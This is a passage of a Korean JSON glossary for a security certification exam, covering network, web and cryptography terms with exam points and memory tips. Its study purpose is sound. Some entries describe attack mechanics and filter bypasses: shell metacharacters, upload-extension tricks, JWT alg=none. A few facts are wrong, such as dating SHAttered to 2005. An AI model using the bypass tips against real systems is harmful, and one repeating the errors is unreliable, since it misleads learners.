        "<strong>출제:</strong> ARP가 무상태(요청하지 않아도 응답을 수용)라는 구조적 결함, 탐지(arp -a의 중복 MAC·arpwatch), 대응(DAI+DHCP Snooping, 정적 ARP, 암호화)이 출제된다.",
        "<strong>함정·암기:</strong> 스위치 환경에서 스니핑의 전제 조건이 되는 공격이다. SSL Stripping·세션 하이재킹과 연결해 서술형으로 자주 나온다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] DNS 캐시 포이즈닝 (DNS Cache Poisoning)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 재귀 질의 과정에서 TXID(16bit)와 출발지 포트를 추측해 위조 응답을 정상 응답보다 먼저 주입, DNS 캐시를 오염시켜 다수 사용자를 악성 사이트로 유도하는 공격(Kaminsky, 2008).",
        "<strong>출제:</strong> 대응책으로 DNSSEC, 소스 포트·TXID 무작위화, 0x20 인코딩, 응답률 제한(RRL), 재귀 질의 제한이 묶여 출제된다.",
        "<strong>함정·암기:</strong> DNSSEC는 서명 검증으로 무결성만 보장하며 기밀성은 제공하지 않는다. 사설 DNS와 공용 DNS의 신뢰 경계도 함께 확인한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] 스니핑 (Sniffing / 도청)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 네트워크를 흐르는 패킷을 수집·열람하는 행위. NIC를 무차별(Promiscuous) 모드로 전환하며, 허브 환경에서는 같은 세그먼트 전체가 보이고 스위치 환경에서는 MAC 플러딩·ARP 스푸핑이 선행되어야 한다.",
        "<strong>출제:</strong> 수동적 스니핑과 능동적 스니핑의 구분, 탐지 도구(ARPWatch·Snort), 대응(암호화·포트 미러링 통제·스위치 포트 보안)이 출제된다.",
        "<strong>함정·암기:</strong> 스니핑 자체는 흔적이 거의 남지 않아 사후 탐지가 어렵다. 그래서 암호화(SSH·TLS·IPSec)가 근본 대책이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] MAC 플러딩 (CAM Table Overflow)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 위조 출발지 MAC을 대량으로 송신해 스위치의 CAM(MAC 주소) 테이블을 포화시키는 공격. 테이블이 가득 차면 스위치가 미지 목적지 프레임을 모든 포트로 플러딩해 허브처럼 동작하므로 스니핑이 가능해진다.",
        "<strong>출제:</strong> port-security maximum·violation(protect/restrict/shutdown) 설정, sticky MAC, 포트별 학습 수 제한이 대응책으로 출제된다.",
        "<strong>함정·암기:</strong> 플러딩은 정상 동작(미지 유니캐스트)의 부작용이므로 테이블 크기를 늘리는 것만으로는 근본 대응이 되지 않는다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] VLAN 호핑 (VLAN Hopping)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 다른 VLAN으로 우회 접근하는 L2 공격. 스위치 간 링크를 trunk로 협상시키는 Switch Spoofing(DTP 악용)과, 태그를 두 번 붙여 native VLAN에서 벗어나는 Double Tagging(802.1Q) 방식이 있다.",
        "<strong>출제:</strong> 대응으로 switchport mode access·nonegotiate, 미사용 포트 shutdown, native VLAN을 사용하지 않는 ID로 변경, 태그되지 않은 프레임 차단이 출제된다.",
        "<strong>함정·암기:</strong> Double Tagging은 단방향(공격자→피해자)만 가능해 응답을 받을 수 없고, native VLAN이 모든 스위치에서 동일할 때 성립한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] BPDU 가드 / 루트 가드 (STP 보호)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> STP 루트 브리지 하이재킹(우선순위 0의 위조 BPDU로 루트 선출을 탈취)을 막는 기능. BPDU Guard는 사용자 포트에서 BPDU 수신 시 포트를 차단(err-disabled)하고, Root Guard는 상위 포트에서 우수 BPDU가 오면 차단한다.",
        "<strong>출제:</strong> BPDU Guard(말단 포트 보호)와 Root Guard(경계 포트 보호)의 적용 위치 차이, Loop Guard·Storm Control과의 구분이 출제된다.",
        "<strong>함정·암기:</strong> BPDU Guard는 스위치 간 연결 포트에 걸면 정상 토폴로지가 끊긴다. 어디에 거는지가 핵심이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] BGP 하이재킹 (BGP Hijacking)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> BGP는 AS-PATH로 경로를 선택하므로, 위조 AS-PATH나 더 구체적인 prefix(/24 등)를 광고해 타 기관의 트래픽을 가로채는 공격. 라우팅 테이블 오염으로 대규모 통신 장애·중간자 공격을 유발한다.",
        "<strong>출제:</strong> 대응으로 RPKI(ROA 기반 발신 검증)·ROV, prefix-list, maximum-prefix, TTL Security(GTSM), TCP MD5가 출제된다. 포트는 179/TCP.",
        "<strong>함정·암기:</strong> BGP에는 자체 인증이 없어 ISP 간 상호 신뢰에 의존한다. route leak(사설 경로 광고)도 같은 계열 사고다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] OSPF 인증 (OSPF Authentication)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> OSPF 라우터 간 Hello·LSA 교환의 신뢰성을 보장하기 위한 인증. 평문 인증과 MD5/SHA 메시지 다이제스트 인증이 있으며, 영역(Area) 단위로 활성화한다.",
        "<strong>출제:</strong> 링크상태 라우팅·Area 0 백본·관리거리 110·프로토콜 89·224.0.0.5(DR/BDR 224.0.0.6)와 함께 passive-interface 설정이 출제된다.",
        "<strong>함정·암기:</strong> 평문 인증은 스니핑으로 그대로 노출되므로 MD5 이상을 써야 하며, 인증 키가 다르면 인접(Adjacency)이 맺어지지 않아 라우팅이 끊긴다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] 802.1X (포트 기반 네트워크 접근제어)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 단말(Supplicant)·스위치/AP(Authenticator)·RADIUS(Authentication Server) 3자 구조로 인증 전에는 네트워크 접근을 차단하는 표준. 무선은 EAP, 유선은 EAPOL로 인증하며 RADIUS는 1812(인증)/1813(과금)을 쓴다.",
        "<strong>출제:</strong> EAP-MD5(취약)·LEAP(취약)·EAP-TLS(상호 인증서)·PEAP(서버 인증서+TLS 터널)·EAP-TTLS의 비교, Controlled/Uncontrolled Port 개념이 출제된다.",
        "<strong>함정·암기:</strong> PEAP는 서버 인증서 검증을 클라이언트가 생략하도록 설정하면 Evil Twin에 무력하다. 인증서 검증 강제가 핵심이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] WEP IV 취약점 (Wired Equivalent Privacy)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> WEP은 RC4에 24bit IV를 붙여 사용하는데, IV 공간이 작아 재사용이 빈번하고 RC4의 약한 키 스케줄과 결합되어 FMS 공격으로 수집 패킷 수만으로 키를 복원할 수 있다(실습 환경에서 수 분 내).",
        "<strong>출제:</strong> WEP→WPA(TKIP+MIC)→WPA2(AES-CCMP)→WPA3(SAE) 세대별 알고리즘 비교가 단골이며, WEP은 사용 금지로 서술한다.",
        "<strong>함정·암기:</strong> WEP의 IV는 암호화되지 않고 평문 전송되며, 키 길이를 늘려도 IV 재사용 문제는 해결되지 않는다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] NAC (Network Access Control)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 단말이 네트워크에 접속하기 전에 보안 정책 준수 여부(백신·패치·OS 버전·계정)를 검사해 허용·격리·차단을 결정하는 접근통제 체계. 802.1X·DHCP·에이전트 기반으로 구현한다.",
        "<strong>출제:</strong> NAC의 3요소(정책 서버·인증/ Enforcement 지점·단말 에이전트), 사전/사후 검사, 격리 VLAN 운용이 출제된다.",
        "<strong>함정·암기:</strong> 비인가 단말을 막는 것이지 내부자 행위를 막는 것이 아니며, 에이전트 없는 단말은 정책 적용이 제한된다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] 봇넷 / C&C (Botnet / Command & Control)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 악성코드에 감염된 다수 좀비 PC(봇)를 원격 명령 서버(C&C)로 통제하는 네트워크. DDoS·스팸·가상화폐 채굴·정보 탈취에 동원되며, Fast Flux와 DGA(도메인 자동 생성)로 추적을 회피한다.",
        "<strong>출제:</strong> 중앙집중형(IRC·HTTP)과 분산형(P2P) C&C 구조, DGA·도메인 플럭싱, 싱크홀·테이크다운 대응이 출제된다.",
        "<strong>함정·암기:</strong> C&C 도메인 차단만으로는 DGA에 무력하다. 주기적 비컨 트래픽 패턴 탐지가 병행되어야 한다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] IP 스푸핑 (IP Spoofing)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 출발지 IP를 위조해 송신하는 공격. UDP·ICMP 기반 반사·증폭 공격(Smurf, DNS/NTP 증폭)에 쓰이며, TCP는 3-way 핸드셰이크 응답을 받을 수 없어 세션 탈취에는 제한적이다.",
        "<strong>출제:</strong> 인그레스/이그레스 필터링(RFC 2827, uRPF), 증폭 공격의 반사율(DNS ANY·NTP monlist), TCP에서 스푸핑이 어려운 이유가 출제된다.",
        "<strong>함정·암기:</strong> SYN 플러드에서 스푸핑을 쓰면 SYN Cookie로 방어하며, 스푸핑 자체를 막는 것은 네트워크 경계의 필터링이다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] 리버스 프록시 / WAF (Reverse Proxy / Web Application Firewall)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 리버스 프록시는 클라이언트 요청을 대신 받아 내부 서버로 전달하며 캐싱·부하분산·TLS 종단을 담당하고, WAF는 HTTP 요청·응답을 검사해 SQLi·XSS·업로드 공격을 차단한다.",
        "<strong>출제:</strong> 포워드 프록시(내부→외부)와 리버스 프록시(외부→내부)의 방향 차이, WAF의 블랙리스트/화이트리스트 방식과 우회 한계가 출제된다.",
        "<strong>함정·암기:</strong> WAF는 근본 대책이 아니며 시그니처 우회(인코딩·분할)가 가능하다. 시큐어코딩이 항상 우선이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] XXE (XML External Entity)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> XML 파서가 외부 엔티티(SYSTEM 선언)를 처리하는 기능을 악용해 로컬 파일을 읽거나(SSRF) 내부망을 탐색하고, 엔티티 재귀 확장으로 DoS(Billion Laughs)를 유발하는 취약점.",
        "<strong>출제:</strong> PoC 구성(DOCTYPE+ENTITY 선언 후 &xxe; 참조), 블라인드 XXE(OOB), Java·PHP·.NET 파서별 방어 설정이 출제된다.",
        "<strong>함정·암기:</strong> DTD 처리를 금지하면 대부분 해결되지만 일부 라이브러리는 기본값이 위험하다. JSON 사용이 가장 단순한 회피책이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] LDAP Injection (LDAP 삽입)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 사용자 입력이 LDAP 검색 필터에 그대로 결합되어 인증 우회나 디렉터리 정보 대량 조회를 유발하는 취약점. *(와일드카드), )(, |(OR) 같은 필터 메타 문자를 조작한다.",
        "<strong>출제:</strong> 입력값에 대한 특수문자 이스케이프(\\2a, \\28, \\29, \\5c), 화이트리스트 검증, 최소 권한 바인드 계정이 대응책으로 출제된다.",
        "<strong>함정·암기:</strong> SQLi와 문법이 다르다. LDAP 필터는 괄호 구조를 맞춰야 하므로 이스케이프 대상 문자를 정확히 외운다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] OS Command Injection (명령어 삽입)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 웹 애플리케이션이 사용자 입력을 셸 명령에 그대로 결합해 실행하는 취약점. 세미콜론(;), 파이프(|), 역따옴표, $() 등으로 추가 명령을 실행하며 시스템 권한을 획득한다.",
        "<strong>출제:</strong> system()·exec()·Runtime.exec() 사용 금지, 허용 목록 기반 인자 검증, 최소 권한 실행, escapeshellarg 적용이 대응책으로 출제된다.",
        "<strong>함정·암기:</strong> 입력값 필터링만으로는 우회가 쉬워 근본 대책이 되지 않는다. 셸을 거치지 않는 API 사용이 원칙이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] IDOR (Insecure Direct Object Reference)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 객체 식별자(게시물 번호·계좌번호·파일명)를 요청 파라미터로 받으면서 소유권·권한 검사를 하지 않아, 값을 바꾸면 타인의 자원에 접근할 수 있는 취약점. 접근통제 결함(BOLA)의 대표 유형.",
        "<strong>출제:</strong> 수평적 권한 상승(같은 등급의 타 사용자 자원 접근)과 수직적 권한 상승(관리자 기능 접근)의 구분, 서버 측 권한 검증 필수 원칙이 출제된다.",
        "<strong>함정·암기:</strong> 식별자를 추측 불가능한 값(UUID)으로 바꾸는 것은 완화일 뿐, 근본 대책은 매 요청마다 세션 사용자와 자원 소유자 일치 검증이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] 웹셸 (Web Shell)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 서버에 업로드된 스크립트(jsp·php·asp)로 원격에서 명령 실행·파일 업로드·DB 접근을 수행하는 백도어. 파일 업로드 취약점, 취약한 플러그인, 탈취된 관리자 계정을 통해 설치된다.",
        "<strong>출제:</strong> 업로드 확장자·MIME·매직바이트 검증, 업로드 디렉터리 실행 권한 제거, 파일명 난수화, 웹쉘 탐지(문자열 패턴·행위)가 출제된다.",
        "<strong>함정·암기:</strong> 확장자만 막으면 .phtml·이중 확장자·Content-Type 조작으로 우회된다. 서버 설정(실행 금지)이 확장자 검증보다 강력하다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] 세션 고정 (Session Fixation)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 공격자가 미리 알고 있는 세션 ID를 피해자에게 사용하게 만든 뒤 그 ID로 로그인 상태를 탈취하는 공격. 서버가 로그인 후 세션 ID를 재발급하지 않을 때 성립한다.",
        "<strong>출제:</strong> 로그인 성공 시 세션 ID 재발급(session_regenerate_id), 세션 쿠키 HttpOnly·Secure·SameSite, 세션 만료 시간 설정이 대응책으로 출제된다.",
        "<strong>함정·암기:</strong> 세션 하이재킹은 세션 ID를 '훔치는' 공격이고, 고정은 '미리 심어두는' 공격이다. 원인이 다르다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] 세션 하이재킹 (Session Hijacking)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 세션 ID·쿠키를 탈취해 사용자로 위장하는 공격. XSS(document.cookie), 스니핑(평문 전송), 세션 고정, 추측 가능한 ID, 물리적 접근으로 이루어진다.",
        "<strong>출제:</strong> 대응(HttpOnly·Secure·SameSite, HTTPS 전구간, 세션 ID 난수화·길이, IP·UA 바인딩, 재인증)이 출제된다.",
        "<strong>함정·암기:</strong> HttpOnly는 XSS를 막지 못하고 쿠키 탈취만 막는다. XSS 대응과 별개로 봐야 한다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] 패스워드 크래킹 (Password Cracking)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 사전 공격(단어 목록), 무차별 대입(Brute Force), 레인보우 테이블(사전 계산 해시), 패스워드 스프레이(소수 암호를 다수 계정에 시도), 크리덴셜 스터핑(유출 재사용)으로 암호를 알아내는 기법.",
        "<strong>출제:</strong> Salt·Key Stretching(PBKDF2·bcrypt·Argon2)의 역할, 계정 잠금·지연·CAPTCHA·MFA 대응이 출제된다.",
        "<strong>함정·암기:</strong> 해시 함수를 빠른 것으로 쓰는 것이 취약점이며, SHA-256 단독보다 bcrypt 같은 전용 함수가 안전하다. 스프레이는 잠금 정책을 우회한다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] 화이트리스트 검증 (허용 목록 기반 입력 검증)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 허용된 문자·형식·길이·범위만 통과시키고 나머지를 거부하는 입력 검증 방식. 블랙리스트(금지 문자 차단)보다 우회 가능성이 현저히 낮다.",
        "<strong>출제:</strong> 서버 측 검증 필수, 정규식·형변환·길이 제한, 컨텍스트별 인코딩(HTML·URL·JS·SQL)과 결합이 출제된다.",
        "<strong>함정·암기:</strong> 클라이언트 측 검증은 우회 가능하므로 참고용일 뿐이며, 검증(Validation)과 인코딩(Encoding)은 서로 대체할 수 없다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] OWASP Top 10 (웹 취약점 10대 목록)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> OWASP가 3~4년 주기로 발표하는 웹 애플리케이션 최대 위험 목록. 2021년판은 A01 접근통제 실패, A02 암호화 실패, A03 인젝션, A04 안전하지 않은 설계, A05 보안 설정 오류, A06 취약·오래된 구성요소, A07 인증 실패, A08 무결성 실패, A09 로깅·모니터링 실패, A10 SSRF다.",
        "<strong>출제:</strong> 2021년 개정에서 A01이 접근통제로 바뀌고 A04(안전하지 않은 설계)가 신설되었으며, XSS가 A03 인젝션으로 통합된 점이 출제된다.",
        "<strong>함정·암기:</strong> 2017년판(A1 인젝션, A7 XSS 별도)과 섞어 외우지 않는다. SSRF가 A10으로 신설된 것도 개정 포인트다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] OAuth 2.0 / OIDC (위임 인가 프레임워크)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> OAuth 2.0은 사용자 자격증명을 넘기지 않고 제3자 앱에 제한된 권한(scope)을 위임하는 인가 프레임워크로 Access Token을 발급한다. OpenID Connect는 그 위에 ID Token(JWT)을 추가해 인증까지 제공한다.",
        "<strong>출제:</strong> Authorization Code Grant(+PKCE), Implicit Grant 폐지 흐름, Client Credentials, Redirect URI 검증, state 파라미터(CSRF 방지)가 출제된다.",
        "<strong>함정·암기:</strong> OAuth 2.0은 인증 프로토콜이 아니라 인가 프로토콜이다. '소셜 로그인'은 OIDC가 담당한다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] JWT (JSON Web Token)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 헤더·페이로드·서명 3부분을 Base64URL로 인코딩한 토큰(header.payload.signature). 서명으로 무결성을 보장하지만 페이로드는 <strong>암호화되지 않아 누구나 디코딩</strong>할 수 있다.",
        "<strong>출제:</strong> alg=none 우회, HS256/RS256 혼동 공격, exp·nbf·iss·aud 검증 누락, 즉시 폐기(블랙리스트) 어려움이 출제된다.",
        "<strong>함정·암기:</strong> JWT에 개인정보·비밀을 담으면 안 되며, 로그아웃 즉시 무효화가 필요하면 서버 측 세션 저장소를 병행한다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] API 보안 (REST/GraphQL 보안)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> API 고유의 위협으로 과도한 데이터 노출, 객체 단위 권한 검증 누락(BOLA), 속도·횟수 제한 부재, 키 노출, GraphQL 질의 깊이·복잡도 공격이 있다.",
        "<strong>출제:</strong> Rate Limiting·쿼터, API 게이트웨이, 스키마 검증, OAuth scope 최소화, mTLS, 요청 서명이 대응책으로 출제된다.",
        "<strong>함정·암기:</strong> 웹 화면에서 숨긴 필드도 API 응답에 포함되면 노출된다. 응답 필드 화이트리스트가 필요하다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] X-Frame-Options (클릭재킹 방지 헤더)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 웹 페이지를 다른 사이트의 프레임(iframe) 안에 삽입할 수 있는지를 제어하는 응답 헤더. DENY(모두 금지), SAMEORIGIN(동일 출처만 허용), ALLOW-FROM(지정 출처) 값을 사용하며, 최신 표준은 CSP의 frame-ancestors 지시자다.",
        "<strong>출제:</strong> 클릭재킹(투명 iframe으로 관리자 클릭 유도) 방어 수단으로 X-Frame-Options와 CSP frame-ancestors가 함께 출제된다.",
        "<strong>함정·암기:</strong> DENY와 SAMEORIGIN을 혼동하면 오답이다. X-Frame-Options는 iframe 삽입만 막고 XSS나 CSRF 자체를 막지는 못한다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] 클라우드 책임분담모델 (Shared Responsibility)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 클라우드 사업자와 고객이 보안 책임을 나누는 모델. IaaS는 고객이 OS·미들웨어·앱·데이터, PaaS는 앱·데이터, SaaS는 데이터·계정·권한을 책임지고 물리·하이퍼바이저는 사업자가 담당한다.",
        "<strong>출제:</strong> 서비스 모델별 책임 경계, 설정 오류(공개 버킷·과도한 IAM), CSPM·CWPP·CSAP 인증이 출제된다.",
        "<strong>함정·암기:</strong> '클라우드는 사업자가 다 알아서 한다'는 오해가 대형 유출의 주원인이다. 대부분의 사고는 고객 영역 설정 오류다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] DES / 3DES (데이터 암호화 표준)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> DES는 64bit 블록·56bit 키의 Feistel 구조 대칭키 암호로 16라운드를 수행하며, 키 공간이 작아 전수조사에 취약(1999년 22시간). 3DES는 DES를 2~3회 적용(EDE)해 키 길이를 112·168bit로 늘린다.",
        "<strong>출제:</strong> DES의 56bit 유효 키, 3DES의 EDE 순서(암호화-복호화-암호화), 블록 크기 64bit로 인한 sweet32 충돌 위험이 출제된다.",
        "<strong>함정·암기:</strong> 3DES는 안전성은 확보되나 성능이 낮고 64bit 블록 한계로 신규 사용이 배제되어 AES로 대체되었다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] SEED / ARIA (국내 표준 블록암호)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> SEED는 1999년 국내 개발된 128bit 블록·128/256bit 키 Feistel 구조 암호로 전자상거래·공인인증에서 사용되었다. ARIA는 2004년 국가 공인 경량 암호로 128bit 블록, 128/192/256bit 키, SPN 구조(AES와 유사)다.",
        "<strong>출제:</strong> SEED(Feistel)와 ARIA(SPN)의 구조 차이, AES·ARIA의 키 길이 조합, 국내 표준 알고리즘 사용 의무 분야가 출제된다.",
        "<strong>함정·암기:</strong> SEED는 블록·키가 128/256bit 조합이지만 ARIA는 128/192/256까지 지원한다. LEA는 128bit 블록 경량 암호(모바일·IoT)다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] SHA-1 취약 (해시 함수 안전성)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> SHA-1은 160bit 출력의 해시 함수로 2005년 SHAttered 등 충돌 쌍이 실제 생성되어 충돌 저항성이 붕괴했다. SHA-2 계열(SHA-256/384/512)과 SHA-3(Keccak)로 대체해야 한다.",
        "<strong>출제:</strong> 해시의 3대 안전성(역상·제2역상·충돌 저항성), MD5·SHA-1 사용 금지, 전자서명·무결성 검증에서의 사용 제한이 출제된다.",
        "<strong>함정·암기:</strong> SHA-1은 충돌은 깨졌지만 역상 공격은 여전히 어렵다. '완전히 무의미'가 아니라 '충돌 저항성 상실'로 서술해야 정확하다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] HMAC (해시 기반 메시지 인증)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 비밀키와 해시 함수를 결합해 메시지 무결성과 송신자 인증을 제공하는 MAC(메시지 인증 코드). HMAC = H((K⊕opad) || H((K⊕ipad) || M)) 구조로 길이 확장 공격을 방어한다.",
        "<strong>출제:</strong> MAC(대칭키 기반, 부인방지 불가)과 전자서명(비대칭키, 부인방지 가능)의 차이, HMAC-SHA256 사용이 출제된다.",
        "<strong>함정·암기:</strong> H(K||M) 같은 단순 결합은 길이 확장 공격에 취약하다. HMAC 구조를 쓰는 이유가 바로 이것이다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] Diffie-Hellman (키 교환 알고리즘)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 이산대수 문제의 난해성을 이용해 안전하지 않은 채널에서 두 당사자가 동일한 대칭 세션키를 합의하는 키 교환 프로토콜. 키를 전송하지 않고 계산으로 도출한다.",
        "<strong>출제:</strong> 중간자 공격(MITM)에 취약해 인증이 필요하다는 점, DH vs ECDH, PFS(순방향 비밀성) 제공, 로그 재사용 공격이 출제된다.",
        "<strong>함정·암기:</strong> DH는 기밀성만 제공하고 상대 인증은 하지 않는다. 전자서명·인증서와 결합해야 MITM을 막을 수 있다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] PKI / CRL (공개키 기반구조)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 인증서 발급·관리·폐지의 신뢰 체계. CA가 인증서에 서명하고, RA가 신원 확인, 저장소가 인증서·CRL을 배포한다. CRL은 폐지 인증서 목록이며 OCSP는 실시간 온라인 조회다.",
        "<strong>출제:</strong> 인증서 폐지 확인(CRL vs OCSP), 인증서 체인 검증, CA·RA·VA의 역할, 공인인증 폐지(2020) 이후 민간 인증 구조가 출제된다.",
        "<strong>함정·암기:</strong> CRL은 배포 주기 사이의 공백이 있어 실시간성이 떨어지고, OCSP는 응답 지연과 프라이버시 이슈가 있다. OCSP Stapling이 절충안이다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] 전자서명 (Digital Signature)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 송신자가 메시지의 해시값을 자신의 개인키로 암호화(서명)하고 수신자가 공개키로 검증하는 기법. 무결성·인증·부인방지 3가지를 보장한다.",
        "<strong>출제:</strong> 서명 생성/검증 절차 순서, 기밀성은 제공하지 않는다는 점, RSA-PSS·ECDSA·KCDSA, 전자서명법상 효력이 출제된다.",
        "<strong>함정·암기:</strong> '개인키로 암호화 = 서명'이라는 설명은 RSA에 한정된 표현이며, 실제로는 해시 후 서명한다. 기밀성은 별도 암호화가 필요하다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] 키 생명주기 (Key Management)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 암호키의 생성→배포→저장→사용→갱신→폐기→파기까지 전 단계를 관리하는 체계. 키는 목적별로 분리(데이터 키·키 암호화 키·서명 키)하고 주기적으로 갱신한다.",
        "<strong>출제:</strong> KEK/DEK 계층 구조, 키 에스크로(복구), HSM·KMS 보관, 키 분리·이중통제 원칙이 출제된다.",
        "<strong>함정·암기:</strong> 키를 소스코드·설정파일에 하드코딩하면 암호화의 의미가 사라진다. 비밀 관리 전용 저장소(Vault·KMS)가 필요하다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] 양자내성암호 (Post-Quantum Cryptography)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 양자컴퓨터의 쇼어 알고리즘(RSA·ECC 무력화)과 그로버 알고리즘(대칭키 안전성 절반 감소)에 대응하는 차세대 공개키 암호. 격자 기반·코드 기반·해시 기반·다변수 방식이 후보이며 NIST가 ML-KEM(Kyber)·ML-DSA(Dilithium) 등을 표준화했다.",
        "<strong>출제:</strong> 쇼어/그로버 알고리즘의 영향 범위, 대칭키는 키 길이 2배(AES-256)로 대응, 하이브리드 전환(PQC+TLS)이 출제된다.",
        "<strong>함정·암기:</strong> '양자컴퓨터가 나오면 모든 암호가 깨진다'는 오해다. 대칭키·해시는 키 길이 확장으로 대응 가능하다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] RC4 / 스트림 암호 (Stream Cipher)",
      "badge": "필수 용어사전",
      "points": [
